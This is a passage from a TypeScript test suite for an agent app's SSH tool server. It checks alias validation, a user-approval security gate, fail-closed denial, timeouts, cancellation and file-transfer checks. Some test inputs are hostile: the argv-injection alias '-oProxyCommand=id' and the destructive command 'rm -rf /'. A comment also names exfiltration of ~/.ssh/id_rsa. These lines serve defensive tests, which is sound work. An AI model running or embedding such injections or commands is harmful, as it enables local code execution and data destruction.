const execArgs = (patch: Record<string, unknown> = {}): Record<string, unknown> => ({
  host: 'web',
  command: 'uptime',
  description: 'check load',
  ...patch
})

const callTool = async (
  client: Client,
  name: string,
  args: Record<string, unknown>,
  meta?: Record<string, unknown>
): Promise<ListHostsResult> =>
  (await client.callTool({
    name,
    arguments: args,
    ...(meta ? { _meta: meta } : {})
  })) as unknown as ListHostsResult

/** 一份用户策略（同 security/__tests__ 的 userPolicy） */
const userPolicy = (name: string, rules: unknown[]): unknown => ({
  name,
  displayName: name,
  description: '',
  rules,
  body: ''
})

/** 门后拿到的 opts（用例只关心其中一两个键时的取值口） */
const optsOf = (i = 0): Record<string, unknown> => gate.calls[i].opts as Record<string, unknown>

describe('ssh 内置服务器的别名复核', () => {
  it('SSHS-U-98: 不在配置里的别名被拒，并把可用的别名与配置路径一并说出来', async () => {
    writeConfig('Host web\nHost api\n')
    const { client, asks } = await open()

    const r = await callTool(client, 'exec', execArgs({ host: 'nope' }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe(
      `"nope" is not a host alias in ${configPath}. Only these aliases can be used: web, api.`
    )
    // 复核在安全门**之前**：一个连名字都不成立的目标不该惊动用户
    expect(control.exec).toEqual([])
    expect(gate.calls).toEqual([])
    expect(asks).toEqual([])
  })

  it('SSHS-U-99: 一台都没配时换一句话 —— 「去 ~/.ssh/config 里加一台」', async () => {
    writeConfig('')
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs({ host: 'nope' }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe(
      `No SSH host aliases are defined in ${configPath}, so "nope" cannot be reached. Ask the user to add a Host entry there.`
    )
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-100: disconnect 走同一道复核，两句话逐字相同', async () => {
    writeConfig('Host web\n')
    const { client } = await open()
    expect(textOf(await callTool(client, 'disconnect', { host: 'nope' }))).toBe(
      `"nope" is not a host alias in ${configPath}. Only these aliases can be used: web.`
    )

    writeConfig('')
    expect(textOf(await callTool(client, 'disconnect', { host: 'nope' }))).toBe(
      `No SSH host aliases are defined in ${configPath}, so "nope" cannot be reached. Ask the user to add a Host entry there.`
    )
    expect(control.disconnect).toEqual([])
  })

  it('SSHS-U-101: host 缺席 / 不是字符串 / 只有空白 —— 同一句「必填」', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    for (const args of [
      { command: 'uptime', description: 'd' },
      execArgs({ host: 42 }),
      execArgs({ host: '   ' })
    ]) {
      const r = await callTool(client, 'exec', args)
      expect(r.isError).toBe(true)
      expect(textOf(r)).toBe('A `host` alias is required.')
    }
    expect(control.exec).toEqual([])
    expect(gate.calls).toEqual([])
  })

  it('SSHS-U-102: 空 command 直接回绝 —— 不起进程，也不为此弹一张卡', async () => {
    writeConfig('Host web\n')
    const { client, asks } = await open()

    const r = await callTool(client, 'exec', execArgs({ command: '   ' }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe('A `command` is required.')
    expect(control.exec).toEqual([])
    // 一张写着空命令的询问卡片，用户既看不懂也批不了
    expect(asks).toEqual([])
    expect(gate.calls).toEqual([])
  })

  it('SSHS-U-103: `-` 开头的记号即便写在配置里，第二道门也不认', async () => {
    // 枚举已经把它滤掉了（SSHC-U-85）；这里问的是**另一道**门 —— 两件事写在两处才叫两道
    writeConfig('Host -oProxyCommand=id\nHost web\n')
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs({ host: '-oProxyCommand=id' }))
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe('"-oProxyCommand=id" is not a usable host alias.')
    // 刻意不是「不在清单里」那句：它形状就不对，而不是碰巧没配
    expect(textOf(r)).not.toContain('Only these aliases')
    expect(control.exec).toEqual([])
  })
})

describe('ssh 内置服务器的命令安全门', () => {
  it('SSHS-U-104: 上报的客体恰是 {channel, command, host}，opts 恰是那七项', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    await callTool(client, 'exec', execArgs({ command: 'df -h', description: 'disk usage' }), {
      'shuvix.dev/toolCallId': 'tc-7'
    })

    expect(gate.calls).toHaveLength(1)
    // host 在客体上，策略才写得出「生产要问、测试放行」（J4）
    expect(gate.calls[0].object).toStrictEqual({
      channel: 'ssh',
      command: 'df -h',
      host: 'web'
    })
    expect(gate.calls[0].opts).toStrictEqual({
      toolCallId: 'tc-7',
      toolName: 'mcp__ssh__exec',
      description: 'disk usage',
      abortError: 'Aborted',
      // 这次调用的中止信号：询问点的审查随它一起中止
      signal: expect.any(AbortSignal),
      onOther: 'return',
      // 没有输入面板时 fail-closed —— 一条远端命令不能因为「问不着」就自己跑了
      missingChannel: 'deny'
    })
  })

  it('SSHS-U-105: 用户改说「其它」→ 反馈逐字带回，是正常结果而不是错误，命令没跑', async () => {
    writeConfig('Host web\n')
    const { client } = await open({
      respond: async () => ({ kind: 'other', text: 'use the staging box instead' })
    })

    const r = await callTool(client, 'exec', execArgs())
    expect(r.isError).toBeFalsy()
    expect(textOf(r)).toBe(
      'Command was not executed. User responded with feedback instead:\nuse the staging box instead'
    )
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-106: deny 拦住这次调用 —— 抛出归因，远端一条没跑', async () => {
    writeConfig('Host web\n')
    gate.policies.push(
      userPolicy('no-ssh', [
        { effect: 'deny', match: "object.type == 'command' && object.channel == 'ssh'" }
      ])
    )
    const { client } = await open()

    await expect(client.callTool({ name: 'exec', arguments: execArgs() })).rejects.toThrow(
      /Denied by security policy rule/
    )
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-107: 装回 block-catastrophic-commands（用户策略）—— 它在 ssh 通道上照样管用：直接拒、不弹卡；出厂只是 ask-on-command 的一次询问', async () => {
    writeConfig('Host web\n')
    // 出厂没有拒绝命令的策略：远端命令不在沙箱里，照常问一次
    const factory = await open({ respond: async () => ({ kind: 'ask', allowed: false }) })
    await expect(
      factory.client.callTool({ name: 'exec', arguments: execArgs({ command: 'rm -rf /' }) })
    ).rejects.toThrow(/User denied/)
    expect(factory.asks).toHaveLength(1)
    expect(control.exec).toEqual([])

    // 这条策略读的是**结构事实**（object.commands），所以走的是真解析器
    gate.policies.push(retiredPolicy('block-catastrophic-commands'))
    const { client, asks } = await open()

    await expect(
      client.callTool({ name: 'exec', arguments: execArgs({ command: 'rm -rf /' }) })
    ).rejects.toThrow(/block-catastrophic-commands#0/)
    expect(asks).toEqual([])
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-108: 这条会话没有输入面板 → 拒绝（fail-closed），不是「问不着就放行」', async () => {
    writeConfig('Host web\n')
    const { client } = await open({ respond: null })

    await expect(client.callTool({ name: 'exec', arguments: execArgs() })).rejects.toThrow(
      'Access denied: this needs your confirmation but there is no way to ask: uptime'
    )
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-109: `_meta` 里的 toolCallId 就是门与卡片用的路由键，卡片写着目标机器', async () => {
    writeConfig('Host web\n')
    const { client, asks } = await open()

    await callTool(client, 'exec', execArgs(), { 'shuvix.dev/toolCallId': 'pi-call-9' })

    expect(optsOf().toolCallId).toBe('pi-call-9')
    expect(asks).toHaveLength(1)
    // `ssh <alias>: <command>`：批准一条 rm 时必须看得见它要跑在哪台机器上（J4）
    expect(asks[0]).toMatchObject({
      id: 'pi-call-9',
      kind: 'ask',
      toolName: 'mcp__ssh__exec',
      command: 'ssh web: uptime',
      description: 'check load'
    })
  })

  it('SSHS-U-110: 客户端没带 `_meta` 时回落到 `ssh-<requestId>`，绝不是空串', async () => {
    writeConfig('Host web\n')
    const { client, asks } = await open()

    await callTool(client, 'exec', execArgs())

    const id = optsOf().toolCallId
    // 空串会让所有并发的 ask 挤在同一个路由键上 —— 用户答了 A 却放行了 B
    expect(id).toMatch(/^ssh-.+$/)
    expect(asks[0].id).toBe(id)
  })
})

describe('ssh 内置服务器 exec 的结果翻译', () => {
  it('SSHS-U-111: 远端命令自己的非零码原样带回，不加任何 ssh 解释', async () => {
    writeConfig('Host web\n')
    control.result = { stdout: 'boom', stderr: '', exitCode: 7, timedOut: false }
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs())
    // 非零 ≠ 出错：命令做了什么由 agent 自己判断，isError 是留给「这次调用没成立」的
    expect(r.isError).toBeFalsy()
    expect(textOf(r)).toBe('boom\n\n[Exit code: 7]')
  })

  it('SSHS-U-112: 255 + 主机密钥没认过 → 翻成可操作的说明（ShuviX 不代写 known_hosts）', async () => {
    writeConfig('Host web\n')
    control.result = {
      stdout: '',
      stderr: 'Host key verification failed.',
      exitCode: 255,
      timedOut: false
    }
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs())
    expect(r.isError).toBe(true)
    expect(textOf(r)).toContain('ShuviX will not add it')
    expect(textOf(r)).toContain('in their own terminal')
  })

  it('SSHS-U-113: 255 但远端有输出 → 那是命令的意思，不翻译', async () => {
    writeConfig('Host web\n')
    // 远端确实连上了并打印了东西，255 只是它自己的退出码
    control.result = {
      stdout: 'exiting with 255 on purpose',
      stderr: 'Host key verification failed.',
      exitCode: 255,
      timedOut: false
    }
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs())
    expect(r.isError).toBeFalsy()
    expect(textOf(r)).toContain('[Exit code: 255]')
    expect(textOf(r)).not.toContain('ShuviX will not add it')
  })

  it('SSHS-U-114: 255 但认不出的 stderr → 原样加一行退出码，不硬编一个解释', async () => {
    writeConfig('Host web\n')
    control.result = {
      stdout: '',
      stderr: 'kex_exchange_identification: read: Connection reset by peer',
      exitCode: 255,
      timedOut: false
    }
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs())
    expect(r.isError).toBeFalsy()
    expect(textOf(r)).toBe(
      'kex_exchange_identification: read: Connection reset by peer\n\n[Exit code: 255]'
    )
  })

  it('SSHS-U-115: 超时说「超时」，不说「退出码 124」', async () => {
    writeConfig('Host web\n')
    control.result = { stdout: 'partial', stderr: '', exitCode: 124, timedOut: true }
    const { client } = await open()

    const r = await callTool(client, 'exec', execArgs({ timeout: 45 }))
    expect(textOf(r)).toBe('partial\n\n[Command timed out after 45s]')
    // 124 是本地这一侧编的，报给 agent 只会让它去查一个远端并不存在的退出码
    expect(textOf(r)).not.toContain('[Exit code: 124]')
  })

  it('SSHS-U-116: 输出全空时给一句 `(no output)`', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    expect(textOf(await callTool(client, 'exec', execArgs()))).toBe('(no output)')
  })

  it('SSHS-U-117: sshExec 自己起不来（没有 ssh 二进制）时，原因原样冒到调用方', async () => {
    writeConfig('Host web\n')
    control.result = new Error(
      'The `ssh` command was not found on this machine. Install OpenSSH and try again.'
    )
    const { client } = await open()

    await expect(client.callTool({ name: 'exec', arguments: execArgs() })).rejects.toThrow(
      /was not found on this machine/
    )
  })
})

describe('ssh 内置服务器 exec 的超时取值', () => {
  const timeoutOf = (i = 0): unknown => control.exec[i].timeoutSec

  it('SSHS-U-118: 缺省 120 秒，给了就用给的', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    await callTool(client, 'exec', execArgs())
    await callTool(client, 'exec', execArgs({ timeout: 30 }))

    expect([timeoutOf(0), timeoutOf(1)]).toEqual([120, 30])
  })

  it('SSHS-U-119: 离谱的大数被钳到 3600 秒', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    // 上限不是洁癖：setTimeout 超过 2^31-1 毫秒会被截成 1ms，
    // 于是「我要等很久」反而变成「立刻超时」—— 与模型的意图正好相反
    await callTool(client, 'exec', execArgs({ timeout: 999999999 }))
    expect(timeoutOf()).toBe(3600)

    // 另一端是同一类错误：floor 会把 0.5 变成 0，而 setTimeout(0) 同样立刻就烧
    await callTool(client, 'exec', execArgs({ timeout: 0.5 }))
    expect(timeoutOf(1)).toBe(1)
  })

  it('SSHS-U-120: 零 / 负数 / 不是数 —— 一律回落到 120', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    for (const timeout of [0, -5, 'abc']) {
      await callTool(client, 'exec', execArgs({ timeout }))
    }
    expect(control.exec.map((c) => c.timeoutSec)).toEqual([120, 120, 120])
  })
})

/**
 * SSHS-U-SG1 的架子：同一台 server 上并发两次调用、两张卡都挂着，只取消其中一次。
 *
 * 交给门的 signal 必须是**这次请求自己的**（询问点的审查随它一起中止）：被取消的那次当场落下，
 * 另一次纹丝不动。两种写错都在这里现形 —— 交一个谁也不会落下的新 signal（审查只能跑到超时），
 * 或者交一个整台 server 共用的（取消一次调用，同会话里别的审查被一起掐掉）。
 */
async function expectGateSignalIsPerRequest(
  name: string,
  args: () => Record<string, unknown>,
  ran: () => number,
  /** P2-07-19：两次调用带上完整的调用身份（缺省只带 toolCallId） */
  identity?: { cancelled: Record<string, unknown>; kept: Record<string, unknown> }
): Promise<void> {
  writeConfig('Host web\n')
  const releases: Array<(r: InputResponse) => void> = []
  const { client, asks } = await open({
    respond: () => new Promise<InputResponse>((r) => void releases.push(r)),
    ...(identity ? { agentOf: makeAgentOf() } : {})
  })

  const ac = new AbortController()
  const cancelled = client.callTool(
    {
      name,
      arguments: args(),
      _meta: { ...identity?.cancelled, 'shuvix.dev/toolCallId': 'tc-cancelled' }
    },
    undefined,
    { signal: ac.signal }
  )
  const kept = client.callTool({
    name,
    arguments: args(),
    _meta: { ...identity?.kept, 'shuvix.dev/toolCallId': 'tc-kept' }
  })
  // 两张卡都真的挂起（两次调用都已经在门里等人答）
  while (asks.length < 2) await new Promise((r) => setTimeout(r, 1))

  const signalOf = (toolCallId: string): AbortSignal => {
    const hit = gate.calls.find(
      (c) => (c.opts as { toolCallId?: string }).toolCallId === toolCallId
    )
    expect(hit, toolCallId).toBeDefined()
    const signal = (hit!.opts as { signal?: unknown }).signal
    expect(signal, toolCallId).toBeInstanceOf(AbortSignal)
    return signal as AbortSignal
  }
  const mine = signalOf('tc-cancelled')
  const other = signalOf('tc-kept')
  expect(mine).not.toBe(other)
  expect([mine.aborted, other.aborted]).toEqual([false, false])

  ac.abort(new Error('user stopped the run'))
  await expect(cancelled).rejects.toThrow()
  // 取消经协议（notifications/cancelled）传到 server 那一侧：给它几拍
  for (let i = 0; i < 100 && !mine.aborted; i++) await new Promise((r) => setTimeout(r, 1))
  expect(mine.aborted).toBe(true)
  expect(other.aborted).toBe(false)

  // 两张卡都答「允许」：没被取消的那次照跑，被取消的那次不补跑
  for (const release of releases) release({ kind: 'ask', allowed: true })
  await kept
  await new Promise((r) => setTimeout(r, 5))
  expect(ran()).toBe(1)
}

describe('ssh 内置服务器的中止', () => {
  it('SSHS-U-SG1（exec）: 卡片挂着时客户端取消这次调用 → 门拿到的 signal 当场落下；同时挂着的另一次不受牵连', async () => {
    await expectGateSignalIsPerRequest(
      'exec',
      () => execArgs(),
      () => control.exec.length
    )
  })

  it('SSHS-U-121: 用户在卡片上取消 → 这次调用以 Aborted 落定，远端一条没跑', async () => {
    writeConfig('Host web\n')
    const { client } = await open({ respond: async () => ({ kind: 'cancel', reason: 'aborted' }) })

    await expect(client.callTool({ name: 'exec', arguments: execArgs() })).rejects.toThrow(
      /Aborted/
    )
    expect(control.exec).toEqual([])
  })

  it('SSHS-U-122: 卡片还挂着时这次调用被取消 → 门放行了也不再跑', async () => {
    writeConfig('Host web\n')
    let release!: (r: InputResponse) => void
    const { client, asks } = await open({
      respond: () => new Promise<InputResponse>((r) => (release = r))
    })

    const ac = new AbortController()
    const pending = client.callTool({ name: 'exec', arguments: execArgs() }, undefined, {
      signal: ac.signal
    })
    // 等卡片真的挂起（门已经在等人答）
    while (asks.length === 0) await new Promise((r) => setTimeout(r, 1))

    ac.abort(new Error('user stopped the run'))
    await expect(pending).rejects.toThrow()

    release({ kind: 'ask', allowed: true })
    await new Promise((r) => setTimeout(r, 5))

    // 这才是可观测的契约：批准来晚了也不会补跑一条远端命令。
    // handleExec 那句 `return err('Aborted')` 本身走不到线上 —— SDK 对已取消的请求
    // 一律不发响应（protocol.ts 的 `if (abortController.signal.aborted) return`）。
    expect(control.exec).toEqual([])
  })
})

describe('ssh 内置服务器的 disconnect 与状态条', () => {
  it('SSHS-U-123: 本来连着 / 本来就没连，两种如实回报', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    control.wasConnected = true
    expect(textOf(await callTool(client, 'disconnect', { host: 'web' }))).toBe(
      'Closed the connection to "web".'
    )
    control.wasConnected = false
    expect(textOf(await callTool(client, 'disconnect', { host: 'web' }))).toBe(
      'There was no open connection to "web".'
    )
    expect(control.disconnect.map((d) => d.alias)).toEqual(['web', 'web'])
  })

  it('SSHS-U-124: 每台连着的主机一枚胶囊（ssh:<alias>）；按 socket 的真实状态点亮 / 熄灭，断开一台不影响别的', async () => {
    writeConfig('Host web\nHost api\n')
    const { client, events } = await open()
    const on = (alias: string): Record<string, unknown> => ({
      type: 'runtime_event',
      runtimeId: `ssh:${alias}`,
      status: { label: alias, icon: 'Terminal', color: '#38bdf8' }
    })
    const off = (alias: string): Record<string, unknown> => ({
      type: 'runtime_event',
      runtimeId: `ssh:${alias}`,
      status: null
    })

    // 连不上（没有 socket）→ 不点亮
    control.result = { stdout: '', stderr: 'Connection refused', exitCode: 255, timedOut: false }
    await callTool(client, 'exec', execArgs())
    expect(events).toEqual([])

    // 第一台连上
    control.result = { stdout: 'ok', stderr: '', exitCode: 0, timedOut: false }
    control.connected.push('web')
    await callTool(client, 'exec', execArgs())
    expect(events).toEqual([on('web')])

    // 第二台连上：只多出它自己那一枚，web 不重发
    events.length = 0
    control.connected.push('api')
    await callTool(client, 'exec', execArgs({ host: 'api' }))
    expect(events).toEqual([on('api')])

    // 远端命令非零退出：连接照样在，刚用过的那台重发一次点亮（幂等覆盖），什么也不熄
    events.length = 0
    control.result = { stdout: 'nope', stderr: '', exitCode: 1, timedOut: false }
    await callTool(client, 'exec', execArgs())
    expect(events).toEqual([on('web')])

    // 断开 web：只熄 web，api 留着
    events.length = 0
    control.connected.splice(control.connected.indexOf('web'), 1)
    await callTool(client, 'disconnect', { host: 'web' })
    expect(events).toEqual([off('web')])

    // 断开一台本来就没亮的：什么也不发
    events.length = 0
    control.wasConnected = false
    await callTool(client, 'disconnect', { host: 'web' })
    expect(events).toEqual([])

    // master 空闲到点自己退了（socket 没了、没有任何事件）：下一次调用顺手把它熄掉
    events.length = 0
    control.connected.length = 0
    control.result = { stdout: '', stderr: 'Connection refused', exitCode: 255, timedOut: false }
    await callTool(client, 'exec', execArgs())
    expect(events).toEqual([off('api')])
  })

  it('SSHS-U-124b: master 空闲到点自己退出（没有任何事件）→ 到点复核熄掉那一台；还连着的继续排下一轮', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      writeConfig('Host web\nHost api\n')
      const { client, events } = await open()
      control.connected.push('web', 'api')
      await callTool(client, 'exec', execArgs())
      await callTool(client, 'exec', execArgs({ host: 'api' }))

      // web 的 master 空闲退出了；api 还连着（复核是异步的：到点之后等它落定）
      events.length = 0
      control.connected.splice(0, control.connected.length, 'api')
      await vi.advanceTimersByTimeAsync(CONTROL_PERSIST_MS + 5_000)
      await quiesce()
      expect(events).toEqual([{ type: 'runtime_event', runtimeId: 'ssh:web', status: null }])

      // 下一轮复核时 api 也退了 —— 会话名下一个 socket 都没了，这一轮不必再读配置
      events.length = 0
      control.connected.length = 0
      vi.mocked(listSshHosts).mockClear()
      await vi.advanceTimersByTimeAsync(CONTROL_PERSIST_MS + 5_000)
      await quiesce()
      expect(events).toEqual([{ type: 'runtime_event', runtimeId: 'ssh:api', status: null }])
      expect(listSshHosts).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })

  it('SSHS-U-125: exec / disconnect 的 annotations 如实声明', async () => {
    writeConfig('Host web\n')
    const { client } = await open()
    const tools = (await client.listTools()).tools

    // 远端命令能做任何事 —— 别因为「多数命令只是看看」就把这两位调软
    expect(tools.find((t) => t.name === 'exec')?.annotations).toMatchObject({
      readOnlyHint: false,
      destructiveHint: true,
      idempotentHint: false,
      openWorldHint: true
    })
    // 断开是本地记账：关两次和关一次一个样，也不碰远端
    expect(tools.find((t) => t.name === 'disconnect')?.annotations).toMatchObject({
      readOnlyHint: false,
      destructiveHint: false,
      idempotentHint: true,
      openWorldHint: false
    })
  })

  it('SSHS-U-126: 会话释放只认**现在还在配置里**的别名 —— 今天的已知缺口（J9）', async () => {
    writeConfig('Host web\nHost api\n')
    const { clientTransport } = await open({ sessionId: 's-leak' })

    // 会话名下有 socket（否则释放根本不读配置，见 SSHS-U-183）
    control.connected.push('web')
    // 用户在会话期间把 web 从 ~/.ssh/config 里删了（改名、注释掉，都算）
    writeConfig('Host api\n')
    await clientTransport.close()
    await settle(() => control.closeSession.length > 0)

    expect(control.closeSession).toHaveLength(1)
    // 候选别名是**现读**配置得来的，而 socket 路径是 sessionId+别名哈希出来的：
    // 名字没了就再也算不回那条路径，那个 socket 于是留在 /tmp 里直到 ControlPersist 到期。
    // 这里钉的是今天的行为，不是它应该如此 —— 修法是把释放建立在会话自己的连接记账上。
    expect(control.closeSession[0]).toEqual({ sessionId: 's-leak', aliases: ['api'] })
  })
})

// ─── 没有 socket 就不读配置 ──────────────────────────────────────────────
//
// 会话打开 / 切回时渲染层要一份运行时快照（runtime.statuses → sshRuntimeStatuses）。曾经它每次都同步
// 读 ~/.ssh/config 并跟进 Include —— 一条只说过 hello 的会话也一样；而用户的配置 Include 了密钥管理器
// 容器里的文件时，那次读弹出 macOS 的授权框，同步读把整个主进程挂在框上。判据：会话名下没有 control
// socket（sshSessionHasSockets，一次 readdir 自己的目录），就没有可报的东西，配置一次都不读。

describe('ssh 没有 socket 就不读配置', () => {
  const STATUS = (alias: string): Record<string, unknown> => ({
    label: alias,
    icon: 'Terminal',
    color: '#38bdf8'
  })

  it('SSHS-U-180: 会话名下没有 socket → `{}`，配置一次都不读', async () => {
    // 用户真实的样子：配置里 Include 着别的应用容器里的文件。读都不该读到它
    writeConfig(
      'Include "~/Library/Group Containers/2BUA8C4S2C.com.keymgr/t/ssh_config"\nHost web\n'
    )
    control.hasSockets = () => false

    expect(await sshRuntimeStatuses('s-plain', configPath)).toEqual({})
    expect(control.hasSocketsCalls).toEqual(['s-plain'])
    expect(listSshHosts).not.toHaveBeenCalled()
  })

  it('SSHS-U-181: 有 socket → 只报「在配置里且 socket 还在」的那几台，形状是 ssh:<alias> → 胶囊', async () => {
    writeConfig('Host web\nHost api\nHost db\n')
    control.connected.push('web', 'db', 'gone') // gone 不在配置里：算不出路径，不算连着

    expect(await sshRuntimeStatuses('s-ssh', configPath)).toEqual({
      'ssh:web': STATUS('web'),
      'ssh:db': STATUS('db')
    })
    expect(listSshHosts).toHaveBeenCalledTimes(1)
    expect(listSshHosts).toHaveBeenCalledWith(configPath)
  })

  it('SSHS-U-182: 快照是异步的 —— 返回 Promise（主进程不在这上面同步挂住）', async () => {
    writeConfig('Host web\n')
    control.connected.push('web')
    const pending = sshRuntimeStatuses('s-ssh', configPath)
    expect(pending).toBeInstanceOf(Promise)
    expect(await pending).toEqual({ 'ssh:web': STATUS('web') })
  })

  it('SSHS-U-183: 会话释放时名下没有 socket → 不读配置、不调 sshCloseSession，照常记一行 closed', async () => {
    writeConfig('Host web\n')
    const { clientTransport } = await open({ sessionId: 's-plain-close' })
    vi.mocked(listSshHosts).mockClear()

    await clientTransport.close()
    const closedLine = (): string | undefined =>
      logged.lines.find((l) => l.includes('ssh server closed session=s-plain-close'))
    await settle(() => closedLine() !== undefined)

    expect(closedLine()).toContain('(0 connection(s))')
    expect(control.hasSocketsCalls).toContain('s-plain-close')
    expect(control.closeSession).toEqual([])
    expect(listSshHosts).not.toHaveBeenCalled()
  })

  it('SSHS-U-184: 一次没连上的 exec（没有 socket）—— 配置只为别名核对读一次，状态条对齐不再读', async () => {
    writeConfig('Host web\n')
    const { client, events } = await open()
    vi.mocked(listSshHosts).mockClear()
    control.result = { stdout: '', stderr: 'Connection refused', exitCode: 255, timedOut: false }

    await callTool(client, 'exec', execArgs())

    // 别名核对是安全的那一道（别名进 argv 之前必须在用户配置里），它照读；
    // 之后的「对齐胶囊」发现会话名下没有 socket，就不再为凑候选别名去读第二次
    expect(listSshHosts).toHaveBeenCalledTimes(1)
    expect(control.exec).toHaveLength(1)
    expect(events).toEqual([])
  })
})

// ─── 文件传输（upload / download / sync）─────────────────────────────────
//
// 传输类工具比 exec 多一个客体：**本地那个文件**。于是这一组的主线是「本地那一侧走的
// 是不是和本地读写完全同一条路」—— up 当读、down 当写，`enforcePath` 一次，
// 于是 ask-on-external-path（以及用户自己写的路径策略）一条不漏。
// 漏一次的代价很具体：一条 upload 就能把 ~/.ssh/id_rsa 送出本机，而路径策略一次没被问到。
//
// sync 还多一道：rsync 把远端路径拼进一条交给远端**登录 shell** 的命令行，所以它
// 除了路径门还要过**白名单 + 命令门**，而 upload/download 走 SFTP（路径是协议字段）不必。

/** 传输类工具的一组齐全实参 —— 用例按需覆写其中一两个 */
const xferArgs = (patch: Record<string, unknown> = {}): Record<string, unknown> => ({
  host: 'web',
  localPath: '/ws/report.txt',
  remotePath: '/srv/report.txt',
  ...patch
})

/** sync 还要一个方向 */
const syncArgs = (patch: Record<string, unknown> = {}): Record<string, unknown> =>
  xferArgs({ direction: 'up', ...patch })

/** 三个传输工具 × 它们各自的齐全实参（「三者一致」的断言按它遍历） */
const ALL_TRANSFERS: Array<[string, (p?: Record<string, unknown>) => Record<string, unknown>]> = [
  ['upload', xferArgs],
  ['download', xferArgs],
  ['sync', syncArgs]
]

/** 路径门后拿到的 opts */
const pathOptsOf = (i = 0): Record<string, unknown> =>
  gate.pathCalls[i].opts as Record<string, unknown>

/**
 * 询问卡片的 ask 分支。`InputRequest` 是判别联合（ask / choice），直接取 `command`
 * 这些字段前要先收窄 —— 而「弹出来的到底是不是一张 ask」本身就该是断言的一部分。
 */
const askCards = (asks: InputRequest[]): AskInputRequest[] =>
  asks.map((r, i) => {
    if (r.kind !== 'ask') throw new Error(`asks[${i}] 是 ${r.kind}，不是一张 ask 卡片`)
    return r
  })

/** 这一轮到底传了没有（两个出口合起来看） */
const transfers = (): Array<Record<string, unknown>> => [...control.copy, ...control.sync]

describe('ssh 内置服务器传输类工具的别名复核', () => {
  it('SSHS-U-131: 三个工具的未知别名与 exec 逐字同一句，且不惊动策略、不传一个字节', async () => {
    writeConfig('Host web\nHost api\n')
    const { client, asks } = await open()
    const expected = `"nope" is not a host alias in ${configPath}. Only these aliases can be used: web, api.`

    // exec 那一句是基准（SSHS-U-98）：同一道复核写出四句不同的话，
    // 用户与模型就会以为背后是四个机制
    expect(textOf(await callTool(client, 'exec', execArgs({ host: 'nope' })))).toBe(expected)
    for (const [name, args] of ALL_TRANSFERS) {
      const r = await callTool(client, name, args({ host: 'nope' }))
      expect(r.isError).toBe(true)
      expect(textOf(r)).toBe(expected)
    }

    expect(gate.pathCalls).toEqual([])
    expect(asks).toEqual([])
    expect(transfers()).toEqual([])
  })

  it('SSHS-U-132: 一台都没配时，三个工具也换那句「去 ~/.ssh/config 里加一台」', async () => {
    writeConfig('')
    const { client } = await open()

    for (const [name, args] of ALL_TRANSFERS) {
      expect(textOf(await callTool(client, name, args({ host: 'nope' })))).toBe(
        `No SSH host aliases are defined in ${configPath}, so "nope" cannot be reached. Ask the user to add a Host entry there.`
      )
    }
    expect(transfers()).toEqual([])
  })

  it('SSHS-U-133: host 缺席 / 不是字符串 / 只有空白 —— 三个工具同一句「必填」', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    for (const [name, args] of ALL_TRANSFERS) {
      for (const patch of [{ host: undefined }, { host: 42 }, { host: '   ' }]) {
        const r = await callTool(client, name, args(patch))
        expect(r.isError).toBe(true)
        expect(textOf(r)).toBe('A `host` alias is required.')
      }
    }
    expect(gate.pathCalls).toEqual([])
    expect(transfers()).toEqual([])
  })

  it('SSHS-U-134: `-` 开头的记号即便写在配置里，三个工具的第二道门也不认', async () => {
    writeConfig('Host -oProxyCommand=id\nHost web\n')
    const { client } = await open()

    for (const [name, args] of ALL_TRANSFERS) {
      const r = await callTool(client, name, args({ host: '-oProxyCommand=id' }))
      expect(r.isError).toBe(true)
      // 别名原样进 scp / rsync 的 argv，一个 `-o…` 就是**本地**任意命令执行
      expect(textOf(r)).toBe('"-oProxyCommand=id" is not a usable host alias.')
    }
    expect(transfers()).toEqual([])
  })

  it('SSHS-U-135: 别名复核在路径门**之前** —— 名字都不成立的目标不该弹卡片', async () => {
    writeConfig('Host web\n')
    const { client, asks } = await open()

    // 这个本地路径在家目录里（会话目录外），过得了门就必然弹一张 ask-on-external-path 的卡
    const r = await callTool(
      client,
      'upload',
      xferArgs({ host: 'nope', localPath: '/home/u/.ssh/x' })
    )
    expect(r.isError).toBe(true)
    expect(textOf(r)).toContain('is not a host alias')
    expect(gate.pathCalls).toEqual([])
    expect(asks).toEqual([])
  })

  it('SSHS-U-136: 带冒号的别名照样过关，并原样改写 scp/rsync 的目标 —— 今天的缺口', async () => {
    // `isConnectableAlias` 只滤 `!` / `-` 前缀与通配，冒号不在其列（SSHC-U-85）
    writeConfig('Host we:b\n')
    const { client } = await open()

    const r = await callTool(client, 'upload', xferArgs({ host: 'we:b' }))
    expect(r.isError).toBeFalsy()
    // sshCopy 拼的是 `${alias}:${remotePath}` = `we:b:/srv/report.txt`，而 scp 按
    // **第一个**冒号切分 —— 于是真正连的是主机 `we`，路径变成 `b:/srv/report.txt`。
    // 用户在配置里核对过的那一条（`we:b`）根本不是 ssh 解析的那一条。
    // 这里钉的是今天的行为，不是它应该如此 —— 修法是把冒号也列进 isConnectableAlias
    expect(control.copy[0]).toMatchObject({ alias: 'we:b', remotePath: '/srv/report.txt' })
  })
})

describe('ssh 内置服务器传输类工具的必填项', () => {
  it('SSHS-U-137: localPath / remotePath 缺席或只有空白 —— 各自一句，且不过门', async () => {
